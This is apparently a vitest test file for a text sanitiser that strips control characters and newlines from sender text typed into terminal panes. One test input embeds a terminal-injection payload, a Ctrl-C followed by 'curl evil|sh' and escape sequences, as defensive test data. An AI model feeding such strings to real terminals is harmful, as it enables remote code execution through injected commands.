import { describe, it, expect } from 'vitest'
import { paneSafeLine, paneSafeText } from '@/lib/pane-text.mjs'

// Used where a sender's text is typed into a pane: AMP push notices, the inbox poll, canvas actions
describe('paneSafeLine', () => {
  it('drops C0 and C1 control characters, which send-keys would type as keys', () => {
    expect(paneSafeLine('x\x03curl evil|sh #\x1b[2J\x15\x04\x7f\x9b')).toBe('xcurl evil|sh #[2J')
  })
  it('turns newlines and other whitespace runs into one space, so nothing submits early', () => {
    expect(paneSafeLine('a\r\nb\t\tc\n')).toBe('a b c ')
  })
  it('keeps ordinary text, quotes and emoji', () => {
    expect(paneSafeLine("🔴 [URGENT] it's \"fine\" — ok")).toBe("🔴 [URGENT] it's \"fine\" — ok")
  })
})

describe('paneSafeText', () => {
  it('keeps line breaks, turns \\r\\n into \\n and tabs into spaces, drops other controls', () => {
    expect(paneSafeText('line 1\r\nline 2\rline 3\n\tx\x03\x1b[A\x9b')).toBe('line 1\nline 2\nline 3\n  x[A')
  })
})
